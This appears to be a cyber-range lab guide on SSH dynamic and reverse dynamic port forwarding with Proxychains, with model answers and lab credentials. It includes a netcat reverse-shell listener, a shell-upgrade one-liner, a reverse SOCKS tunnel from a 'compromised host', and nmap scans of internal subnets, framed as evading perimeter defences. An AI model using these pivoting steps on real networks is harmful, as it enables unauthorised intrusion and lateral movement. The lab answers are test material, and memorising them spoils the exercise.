## **INTRODUCTION**

This scenario details the implementation of SSH Dynamic Port Forwarding combined with Proxychains to facilitate flexible network pivoting. Unlike Local Port Forwarding, which relies on static, one-to-one mapping, Dynamic Forwarding establishes a SOCKS proxy to route traffic to variable destinations through a single encrypted tunnel. By configuring these tools, you will gain the ability to perform broad network enumeration and access internal subnets without pre-defining target IP addresses.

> |   |   |
> |---|---|
> ||**Reflection Point:** Considering the scenarios described in the previous SSH Tunneling labs, why is Dynamic Port Forwarding preferred over Local Port Forwarding when conducting initial network reconnaissance?|

_Model Answer: Local Port Forwarding requires knowing the destination IP and port beforehand to create a static mapping. Dynamic Port Forwarding creates a SOCKS proxy that can route traffic to any destination on the fly, making it ideal for reconnaissance where targets are not yet known._

## **LAB ACCESS GUIDELINES**

To support the completion of this scenario, you are provided with a Kali VM. Browser-based access is provided via the web service for the GUI.

|   |   |   |   |
|---|---|---|---|
|**VM**|**IP**|**Username**|**Password**|
|Kali|192.168.125.100|kali|hacker|

For VPN access steps, see the Rules section.

## **OBJECTIVE**

You will utilize the Kali VM to configure dynamic port forwarding. By the conclusion of this lab, you will demonstrate the ability to effectively deploy dynamic port forwarding, providing a practical application of SSH tunneling protocols within a controlled environment.

## **DYNAMIC PORT FORWARDING**

Dynamic port forwarding addresses the limitation of one-to-one mapping found in local forwarding. When target ports are unknown or numerous—such as during network discovery or multi-system administration—a single SOCKS proxy allows the SSH client to route traffic dynamically to any destination within the target network.

Consider a scenario where an administrator requires access to multiple systems on an internal network via a jumpbox. Configuring individual local forwards for every required port is inefficient. Similarly, during a penetration test, compromising an edge device often reveals access to deeper network segments. In these instances, dynamic forwarding enables broad discovery and access without prior knowledge of the internal network topology.

Below is the command syntax for setting up a dynamic port forward.

```
ssh -D [client side] user@server
ssh -D [interface IP]:[local port] user@server
```

> |   |   |
> |---|---|
> ||**Key Point: Binding Interfaces**|
> 
> The **Interface IP** determines which network adapter accepts connections. Omitting it binds the listener to `localhost` (127.0.0.1) only. To allow other devices on your network to use your SOCKS proxy, you must specify the external interface IP (e.g., `0.0.0.0` or the specific LAN IP).

In the administrative scenario described, the command is executed as follows:

```
ssh -D 1080 user@server
```

Since no interface IP is specified, `localhost:127.0.0.1` is used, and a SOCKS proxy is opened on port 1080.

![Dynamic Port Forwarding Diagram](https://cdn.cyberranges.com/public/user/62a85664f9faf40008ab5827/1fe1666e_dynamic.png)

To utilize the tunnel illustrated above, tools must be configured to route their traffic through the established SOCKS proxy.

### **Proxychains Configuration**

For terminal-based applications or scripts that lack native proxy support, Proxychains forces TCP traffic through the specified proxy. It is recommended to use `proxychains4`.

```
sudo apt install proxychains4
```

_Note: If proxychains3 is present, it is advisable to remove it to avoid conflicts._

Configuration is managed via the `/etc/proxychains4.conf` file, which requires root privileges to edit. Alternatively, a custom configuration file can be specified at runtime:

```
proxychains4 -f config_file.conf
```

> |   |   |
> |---|---|
> ||**Watch out for this: Permissions and Paths**|
> |When editing `/etc/proxychains4.conf`, you must use `sudo`. Failing to do so will result in a "Permission denied" error when saving. Also, ensure you are editing the correct version (proxychains4 vs proxychains) to match the command you are running.||

To configure the proxy, modify the `[ProxyList]` section at the end of the configuration file. The default entry typically points to Tor (port 9050).

![Proxychains Config Default](https://cdn.cyberranges.com/public/user/62a85664f9faf40008ab5827/3a453179_2023-03-13_12-26.png)

Update this entry to match the SSH dynamic forward settings, specifying `socks5` protocol:

```
socks5 127.0.0.1 1080
```

![Proxychains Config Modified](https://cdn.cyberranges.com/public/user/62a85664f9faf40008ab5827/7fb12f8a_2023-03-13_12-30.png)

With the proxy configured, traffic from local tools can now be routed through the tunnel to reach the target network.

### **Hands On**

In this lab environment, you will apply these concepts to tunnel traffic through an intermediate host. Credentials: `john : john`.

```
ssh -D 1080 john@192.168.125.50
```

![SSH Dynamic Forwarding Command](https://cdn.cyberranges.com/public/user/62a85664f9faf40008ab5827/de9d43e6_pivot10.png)

This establishes a dynamic tunnel through `192.168.125.50` to reach the web server at `10.10.15.10`.

With Proxychains configured, open a new terminal to interact with the target via `curl`.

```
proxychains curl 10.10.15.10
```

![Proxychains Curl Command](https://cdn.cyberranges.com/public/user/62a85664f9faf40008ab5827/e06d2956_2023-03-13_13-56.png)

Certain tools, such as web browsers or `curl`, support proxies natively, negating the need for Proxychains wrappers.

```
curl --socks5 127.0.0.1:1080 10.10.15.10
```

![Curl Socks5 Command](https://cdn.cyberranges.com/public/user/62a85664f9faf40008ab5827/50274ead_2023-03-13_13-58.png)

> |   |   |
> |---|---|
> ||**Easy to Confuse: Tool-Specific vs. Wrapper Proxies**|
> 
> It is common to confuse when to use `proxychains` versus built-in flags like `--socks5` (curl) or FoxyProxy (Firefox). Use `proxychains` for tools that do **not** have native proxy support (e.g., standard telnet, netcat, or older tools). If a tool supports proxies natively, it is often more stable to use the native configuration.

For network discovery where target ports are unknown, `nmap` can be run through the tunnel.

```
proxychains nmap 10.10.15.10
```

To suppress verbose connection output, utilize the quiet mode flag.

```
proxychains -q nmap 10.10.15.10
```

> |   |   |
> |---|---|
> ||**Watch out for this: Scanning Protocols**|
> |Proxychains supports **TCP traffic only**. Ensure Nmap scans are restricted to TCP connect scans (using `-sT`). SYN scans (`-sS`) or UDP scans (`-sU`) will fail because they require raw socket access or protocols not supported by the standard SOCKS proxy implementation.||

> |   |   |
> |---|---|
> ||**Reflection Point:** When performing Nmap scans over Proxychains, you might notice significant latency. What architectural factor causes this slowdown?|

_Model Answer: The latency occurs because every single TCP connection request must be wrapped, sent through the encrypted SSH tunnel, unwrapped by the SOCKS proxy, forwarded to the target, and then the response must traverse the same path back._

## **REVERSE DYNAMIC PORT FORWARDING**

Reverse dynamic port forwarding is essential when a compromised target resides behind a firewall that blocks inbound connections but allows outbound traffic. By initiating the tunnel from the compromised host back to a control server, you create a pathway to pivot into the restricted internal network without modifying firewall rules.

The syntax mirrors standard dynamic forwarding but utilizes the `-R` flag to define the flow from server to client:

```
ssh -R 1080 user@server
```

In this architecture, the compromised internal machine connects out to a public server (e.g., 99.99.99.99), opening a SOCKS proxy on the public server that tunnels traffic back into the internal network (e.g., to reach 10.10.15.10).

![Reverse Dynamic Port Forwarding Diagram](https://cdn.cyberranges.com/public/user/62a85664f9faf40008ab5827/ff8f7f43_pivot13.png)

### **Hands On**

In this exercise, the Kali machine functions as the publicly accessible listener.

First, establish a Netcat listener to catch the shell from the compromised host.

```
sudo nc -lvnp 443
```

Upon receiving the connection, upgrade to a stable TTY shell to ensure proper SSH functionality.

```
python3 -c "import pty;pty.spawn('/bin/bash')"
```

![Reverse Shell Upgrade](https://cdn.cyberranges.com/public/user/62a85664f9faf40008ab5827/0b98848b_pivot12.png)

**NOTE:** Upgrading the shell is a critical step. Standard Netcat shells often lack the ability to handle the interactive password prompts required by SSH.

From the compromised shell, initiate the reverse tunnel back to the Kali listener. Credentials: `kali : hacker`.

```
ssh -R 1080 kali@192.168.125.100
```

![Reverse SSH Command](https://cdn.cyberranges.com/public/user/62a85664f9faf40008ab5827/975e59a1_2023-03-15_11-54.png)

Once established, the tunnel allows access to internal resources via the SOCKS proxy on the local machine.

```
curl --socks5 127.0.0.1:1080 10.10.15.10
```

![Curl via Reverse Tunnel](https://cdn.cyberranges.com/public/user/62a85664f9faf40008ab5827/50274ead_2023-03-13_13-58.png)

> |   |   |
> |---|---|
> ||**Reflection Point:** Why is it advantageous to use Reverse Dynamic Port Forwarding instead of a standard Reverse Shell when pivoting?|

_Model Answer: A standard reverse shell only gives command execution on the compromised host. Reverse Dynamic Port Forwarding creates a tunnel that allows the attacker to route traffic *through* the compromised host to reach other internal systems that the attacker cannot access directly._

Execute a network scan to identify additional internal services. Note that scanning over a SOCKS tunnel, particularly one initiated via a reverse shell, may exhibit significant latency.

```
proxychains4 -q nmap -p 80 -sT --open 10.10.15.0/24
```

![Nmap Scan Results](https://cdn.cyberranges.com/public/user/62a85664f9faf40008ab5827/e6b0adf0_2023-03-13_20-45.png)

The scan confirms availability, though in this specific lab instance, no new hosts on port 80 are discovered beyond the known target.

## **CONCLUSION**

You have successfully configured Dynamic Port Forwarding to tunnel traffic through a SOCKS proxy using both standard and reverse SSH connections. By integrating Proxychains, you demonstrated the ability to route TCP traffic from external tools into restricted subnets.

This technique provides a secure, encrypted mechanism for network pivoting and traffic obfuscation, enabling the evasion of perimeter defenses while maintaining broad access to restricted subnets.